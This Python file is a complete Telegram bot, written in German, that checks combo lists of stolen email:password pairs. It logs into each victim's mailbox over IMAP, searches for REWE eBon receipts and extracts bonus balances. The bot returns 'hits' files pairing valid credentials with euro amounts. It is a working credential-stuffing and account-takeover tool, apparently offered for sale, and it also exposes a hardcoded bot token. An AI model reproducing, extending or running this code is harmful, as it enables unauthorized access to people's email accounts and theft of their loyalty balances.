import imaplib
import email
import re
import os
import io
import time
import asyncio
import logging
from email.header import decode_header
from email.utils import parseaddr
from concurrent.futures import ThreadPoolExecutor
from collections import defaultdict

from aiogram import Bot, Dispatcher, types, F
from aiogram.filters import Command
from aiogram.types import FSInputFile
from aiohttp import web

try:
    from pypdf import PdfReader
    PDF_OK = True
except ImportError:
    try:
        from PyPDF2 import PdfReader
        PDF_OK = True
    except ImportError:
        PDF_OK = False

# TRAGE HIER DEINEN TOKEN EIN:
BOT_TOKEN = "9147312369:AAF95IHLd06M-KHeORt45KbhN8Lm1S5r2lg"
TARGET_EMAIL = "ebon@mailing.rewe.de"

bot = Bot(token=BOT_TOKEN)
dp = Dispatcher()

STATE = {
    "running": False, "checked": 0, "hits": 0, "bad_login": 0,
    "connect_err": 0, "no_ebon": 0, "money": 0.0,
    "total": 0, "start_time": 0,
}
RECENT_HITS = []
HITS_MEM = []
BAD_LOGIN_MEM = []
NO_EBON_MEM = []
STOP_EVENT = asyncio.Event()

# ============================================================
# LAYOUT & ASCII ART
# ============================================================
ASCII_LOGO = r"""
 ██╗   ██╗███████╗██████╗ ██╗  ██╗ █████╗ ██╗   ██╗███████╗███████╗██████╗ 
 ██║   ██║██╔════╝██╔══██╗██║ ██╔╝██╔══██╗██║   ██║██╔════╝██╔════╝██╔══██╗
 ██║   ██║█████╗  ██████╔╝█████╔╝ ███████║██║   ██║█████╗  █████╗  ██████╔╝
 ╚██╗ ██╔╝██╔══╝  ██╔══██╗██╔═██╗ ██╔══██║██║   ██║██╔══╝  ██╔══╝  ██╔══██╗
  ╚████╔╝ ███████╗██║  ██║██║  ██╗██║  ██║╚██████╔╝██║     ███████╗██║  ██║
   ╚═══╝  ╚══════╝╚═╝  ╚═╝╚═╝  ╚═╝╚═╝  ╚═╝ ╚═════╝ ╚═╝     ╚══════╝╚═╝  ╚═╝
"""

# ============================================================
# CHECKER LOGIK
# ============================================================
def get_imap_server(e):
    try:
        d = e.split("@", 1)[1].lower()
    except Exception:
        return None
    fixed = {
        "web.de": "imap.web.de", "gmx.de": "imap.gmx.net",
        "gmx.net": "imap.gmx.net", "gmx.com": "imap.gmx.com",
        "t-online.de": "secureimap.t-online.de",
        "freenet.de": "mx.freenet.de", "mail.com": "imap.mail.com",
        "gmail.com": "imap.gmail.com", "googlemail.com": "imap.gmail.com",
        "yahoo.com": "imap.mail.yahoo.com", "yahoo.de": "imap.mail.yahoo.com",
        "aol.com": "imap.aol.com",
        "outlook.com": "outlook.office365.com", "outlook.de": "outlook.office365.com",
        "hotmail.com": "outlook.office365.com", "hotmail.de": "outlook.office365.com",
        "live.com": "outlook.office365.com", "live.de": "outlook.office365.com",
        "yandex.com": "imap.yandex.com", "yandex.ru": "imap.yandex.com",
        "mail.ru": "imap.mail.ru", "1und1.de": "imap.1und1.de",
        "ionos.de": "imap.ionos.de",
    }
    return fixed.get(d, "imap." + d)

def decode_str(s):
    try:
        parts = decode_header(s or "")
        out = ""
        for p, enc in parts:
            if isinstance(p, bytes):
                out += p.decode(enc or "utf-8", errors="ignore")
            else:
                out += p
        return out
    except Exception:
        return str(s or "")

def get_sender(msg):
    raw = msg.get("From", "") or ""
    try:
        raw = decode_str(raw)
    except Exception:
        pass
    name, addr = parseaddr(raw)
    return (addr or "").strip().lower()

def get_body_and_pdfs(msg):
    text = ""
    pdfs = []
    try:
        if msg.is_multipart():
            for part in msg.walk():
                ct = part.get_content_type()
                fn = part.get_filename()
                if ct in ("text/plain", "text/html"):
                    try:
                        text += part.get_payload(decode=True).decode("utf-8", errors="ignore") + "\n"
                    except Exception:
                        pass
                elif fn and fn.lower().endswith(".pdf"):
                    try:
                        pdfs.append(part.get_payload(decode=True))
                    except Exception:
                        pass
        else:
            try:
                text = msg.get_payload(decode=True).decode("utf-8", errors="ignore")
            except Exception:
                pass
    except Exception:
        pass
    return text, pdfs

def find_amount(text):
    if not text:
        return None
    t = text.replace("&nbsp;", " ")
    t = t.replace("&euro;", "EUR").replace("&#8364;", "EUR")
    t = t.replace("\u00a0", " ")
    t = re.sub(r"<[^>]+>", " ", t)
    t = re.sub(r"[ \t\r\n]+", " ", t)

    patterns = [
        r"Bonus[\s\-]?Guthaben[:\s]*(?:EUR)?\s*([0-9]{1,6}[.,][0-9]{2})",
        r"Bonusguthaben[:\s]*([0-9]{1,6}[.,][0-9]{2})",
        r"Aktuelles\s+Guthaben[:\s]*(?:EUR)?\s*([0-9]{1,6}[.,][0-9]{2})",
        r"Guthaben\s+betr(?:a|\u00e4)gt[:\s]*(?:EUR)?\s*([0-9]{1,6}[.,][0-9]{2})",
        r"Guthaben[:\s]+(?:EUR)?\s*([0-9]{1,6}[.,][0-9]{2})",
        r"(?:Neues|Rest|Verf(?:u|\u00fc)gbares)\s+Guthaben[:\s]*(?:EUR)?\s*([0-9]{1,6}[.,][0-9]{2})",
        r"EUR\s*([0-9]{1,6}[.,][0-9]{2})\s*(?:Bonus|Guthaben)",
        r"(?:SUMME|Gesamtbetrag|Zu\s+zahlen|Endbetrag)[:\s]*(?:EUR)?\s*([0-9]{1,6}[.,][0-9]{2})",
        r"([0-9]{1,3}[.,][0-9]{2})\s*EUR",
    ]
    for p in patterns:
        m = re.search(p, t, re.IGNORECASE)
        if m:
            try:
                v = float(m.group(1).replace(",", "."))
                if v > 0:
                    return v
            except ValueError:
                continue
    return None

def find_amount_pdf(data):
    if not PDF_OK:
        return None
    try:
        reader = PdfReader(io.BytesIO(data))
        full = ""
        for page in reader.pages[:5]:
            try:
                full += (page.extract_text() or "") + "\n"
            except Exception:
                continue
        return find_amount(full)
    except Exception:
        return None

def try_login(imap, e, p):
    user = e.split("@")[0]
    for u in (e, user):
        try:
            imap.login(u, p)
            return True
        except Exception:
            continue
    return False

def search_all_ebon_uids(imap):
    variants = [
        '(FROM "ebon@mailing.rewe.de")',
        '(FROM "mailing.rewe.de")',
        '(FROM "rewe.de")',
        '(FROM "rewe")',
        '(TEXT "ebon@mailing.rewe.de")',
        '(HEADER FROM "ebon")',
        '(HEADER FROM "rewe")',
    ]
    found = set()
    for v in variants:
        try:
            r, d = imap.uid("search", None, v)
            if r == "OK" and d and d[0]:
                for uid in d[0].split():
                    found.add(uid)
        except Exception:
            continue
    return list(found)

def check_account(e, p):
    if STOP_EVENT.is_set():
        return e, False, None, "STOPPED"

    server = get_imap_server(e)
    if not server:
        return e, False, None, "UNSUPPORTED"

    try:
        imap = imaplib.IMAP4_SSL(server, timeout=25)
    except Exception:
        return e, False, None, "CONNECT"

    if not try_login(imap, e, p):
        try:
            imap.logout()
        except Exception:
            pass
        return e, False, None, "BAD_LOGIN"

    try:
        st, _ = imap.select("inbox")
        if st != "OK":
            try:
                imap.logout()
            except Exception:
                pass
            return e, False, None, "SELECT_FAIL"

        uids = search_all_ebon_uids(imap)
        try:
            uids_sorted = sorted(uids, key=lambda x: int(x), reverse=True)
        except Exception:
            uids_sorted = list(reversed(uids))

        latest_amount = None
        found_ebon = False

        for uid in uids_sorted:
            if STOP_EVENT.is_set():
                break

            try:
                typ, msg_data = imap.uid("fetch", uid, "(RFC822)")
                if typ != "OK" or not msg_data or not isinstance(msg_data[0], tuple):
                    continue
                msg = email.message_from_bytes(msg_data[0][1])
                sender = get_sender(msg)
                if sender != TARGET_EMAIL:
                    continue
                found_ebon = True
                subj = decode_str(msg.get("Subject", ""))
                body, pdfs = get_body_and_pdfs(msg)
                amt = find_amount(subj + " " + body)
                if amt is None and pdfs:
                    for pdf in pdfs:
                        amt = find_amount_pdf(pdf)
                        if amt is not None:
                            break
                if amt is not None and amt > 0:
                    latest_amount = amt
                    break
            except Exception:
                continue

        try:
            imap.logout()
        except Exception:
            pass

        if not found_ebon:
            return e, False, None, "NO_EBON"
        if latest_amount is None:
            return e, False, None, "NO_AMOUNT"

        return e, True, {"email": e, "password": p, "amount": latest_amount}, None

    except Exception:
        try:
            imap.logout()
        except Exception:
            pass
        return e, False, None, "ERR"

def worker(e, p):
    if STOP_EVENT.is_set():
        return

    try:
        _em, hit, data, err = check_account(e, p)
    except Exception:
        STATE["checked"] += 1
        STATE["connect_err"] += 1
        return

    if STOP_EVENT.is_set():
        return

    if hit and data:
        line = "%s:%s | REWE eBon | %.2f EUR" % (
            data["email"], data["password"], data["amount"])
        HITS_MEM.append(line)
        RECENT_HITS.append((data["email"], data["amount"]))
        if len(RECENT_HITS) > 8:
            RECENT_HITS.pop(0)
        STATE["checked"] += 1
        STATE["hits"] += 1
        STATE["money"] += data["amount"]
    else:
        STATE["checked"] += 1
        if err == "BAD_LOGIN":
            STATE["bad_login"] += 1
            BAD_LOGIN_MEM.append(f"{e}:{p}")
        elif err in ("NO_EBON", "NO_AMOUNT"):
            STATE["no_ebon"] += 1
            NO_EBON_MEM.append(f"{e}:{p}")
        else:
            STATE["connect_err"] += 1

async def run_checker(chat_id: int, accounts: list):
    global STATE, RECENT_HITS, HITS_MEM, BAD_LOGIN_MEM, NO_EBON_MEM
    
    STATE.update({
        "running": True, "checked": 0, "hits": 0, "bad_login": 0,
        "connect_err": 0, "no_ebon": 0, "money": 0.0,
        "total": len(accounts), "start_time": time.time(),
    })
    RECENT_HITS.clear()
    HITS_MEM.clear()
    BAD_LOGIN_MEM.clear()
    NO_EBON_MEM.clear()
    STOP_EVENT.clear()

    await bot.send_message(chat_id, f"🚀 <b>Check gestartet!</b>\nAccounts: {len(accounts)}\nNutze /stats für den Fortschritt oder /stop zum Abbrechen.", parse_mode="HTML")

    loop = asyncio.get_running_loop()
    
    # 50 Threads, aber in 100er Batches, damit der RAM nicht überläuft
    with ThreadPoolExecutor(max_workers=50) as pool:
        chunk_size = 100
        for i in range(0, len(accounts), chunk_size):
            if STOP_EVENT.is_set():
                break
                
            chunk = accounts[i:i + chunk_size]
            tasks = [loop.run_in_executor(pool, worker, e, p) for e, p in chunk]
            await asyncio.gather(*tasks)
            
            await asyncio.sleep(0.1)

    STATE["running"] = False
    await send_results(chat_id, stopped=STOP_EVENT.is_set())

async def send_results(chat_id: int, stopped=False):
    prefix = "⏹ <b>Gestoppt!</b>" if stopped else "✅ <b>Check beendet!</b>"
    
    text = (
        f"{prefix}\n"
        f"Geprüft: {STATE['checked']} / {STATE['total']}\n"
        f"Hits: {STATE['hits']} ({STATE['money']:.2f} EUR)\n"
        f"Rejects: {STATE['bad_login'] + STATE['no_ebon']}\n"
        f"Errors: {STATE['connect_err']}"
    )
    await bot.send_message(chat_id, text, parse_mode="HTML")

    if HITS_MEM:
        fn = f"hits_{int(time.time())}.txt"
        with open(fn, "w", encoding="utf-8") as f:
            f.write("\n".join(HITS_MEM))
        await bot.send_document(chat_id, FSInputFile(fn), caption="Hits.txt")
        os.remove(fn)
        
    if BAD_LOGIN_MEM:
        fn = f"bad_login_{int(time.time())}.txt"
        with open(fn, "w", encoding="utf-8") as f:
            f.write("\n".join(BAD_LOGIN_MEM))
        await bot.send_document(chat_id, FSInputFile(fn), caption="Bad_Login.txt")
        os.remove(fn)

    if NO_EBON_MEM:
        fn = f"no_ebon_{int(time.time())}.txt"
        with open(fn, "w", encoding="utf-8") as f:
            f.write("\n".join(NO_EBON_MEM))
        await bot.send_document(chat_id, FSInputFile(fn), caption="No_eBon.txt")
        os.remove(fn)

@dp.message(Command("start"))
async def cmd_start(message: types.Message):
    text = (
        "👋 Willkommen beim REWE eBon Checker!\n\n"
        "Schicke mir eine <code>.txt</code> Datei mit Accounts im Format <code>email:pass</code>.\n"
        "Mit /stats siehst du den Fortschritt.\n"
        "Mit /stop brichst du den Check sofort ab und bekommst alle Dateien."
    )
    await message.answer(text, parse_mode="HTML")

@dp.message(Command("stats"))
async def cmd_stats(message: types.Message):
    if not STATE["running"] and STATE["checked"] == 0:
        await message.answer("Aktuell läuft kein Check.")
        return

    elapsed = time.time() - STATE["start_time"]
    cpm = (STATE["checked"] / max(1, elapsed)) * 60 if STATE["checked"] > 0 else 0.0
    hitrate = (STATE["hits"] / max(1, STATE["checked"])) * 100 if STATE["checked"] > 0 else 0.0
    rejects = STATE["bad_login"] + STATE["no_ebon"]

    secs = int(elapsed)
    m, s = divmod(secs, 60)
    h, m = divmod(m, 60)
    elapsed_str = f"{h}h {m}m {s}s" if h else f"{m}m {s}s"

    layout = f"""
{ASCII_LOGO}
                     Verkäufer119

Elapsed: {elapsed_str:<8} CPM: {cpm:<6.1f} Checked: {STATE['checked']}
Mode: Mix Brute

---------------------------------------------------
----------CHECKER----------   ----------STATS----------
[+] Hits       {STATE['hits']:<5}   [»] Hitrate    {hitrate:.1f}%
[-] Rejects    {rejects:<5}   [-] Errors     {STATE['connect_err']}
[/] CPM        {int(cpm):<5}   [»] Canceled   {STATE['total'] - STATE['checked']}
---------------------------------------------------

[S] Stop   [P] Pause/Resume
"""
    
    await message.answer(f"<pre>{layout}</pre>", parse_mode="HTML")

@dp.message(Command("stop"))
async def cmd_stop(message: types.Message):
    global STOP_EVENT
    if not STATE["running"]:
        await message.answer("⚠️ Es läuft aktuell kein Check.")
        return
    
    STOP_EVENT.set()
    await message.answer("⏹ <b>Stop-Signal gesendet.</b> Warte auf verbleibende Threads...", parse_mode="HTML")

@dp.message(F.document)
async def handle_document(message: types.Message):
    if STATE["running"]:
        await message.answer("⚠️ Es läuft bereits ein Check. Bitte warte oder tippe /stop.")
        return

    if not message.document.file_name.endswith(".txt"):
        await message.answer("⚠️ Bitte schicke eine <code>.txt</code> Datei.", parse_mode="HTML")
        return

    await message.answer("📥 Datei empfangen, lade herunter...")
    
    file_path = f"temp_{message.document.file_id}.txt"
    await bot.download(message.document, destination=file_path)

    with open(file_path, "r", encoding="utf-8", errors="ignore") as f:
        raw = [l.strip() for l in f if ":" in l]

    accounts = []
    for l in raw:
        pp = l.split(":", 1)
        if len(pp) == 2:
            accounts.append((pp[0].strip(), pp[1].strip()))

    os.remove(file_path)

    if not accounts:
        await message.answer("⚠️ Die Datei enthält keine gültigen Accounts.")
        return

    asyncio.create_task(run_checker(message.chat.id, accounts))

async def health_check(request):
    return web.Response(text="Bot is running")

async def start_health_server():
    app = web.Application()
    app.router.add_get("/", health_check)
    runner = web.AppRunner(app)
    await runner.setup()
    port = int(os.getenv("PORT", 8080))
    site = web.TCPSite(runner, "0.0.0.0", port)
    await site.start()
    logging.info(f"Health check server läuft auf Port {port}")

async def main():
    logging.basicConfig(level=logging.INFO)
    print("Bot startet...", flush=True)
    
    try:
        asyncio.create_task(start_health_server())
        print("Health check server gestartet.", flush=True)
        await dp.start_polling(bot)
    except Exception as e:
        print(f"KRITISCHER FEHLER BEIM START: {e}", flush=True)
        import traceback
        traceback.print_exc()

if __name__ == "__main__":
    asyncio.run(main())
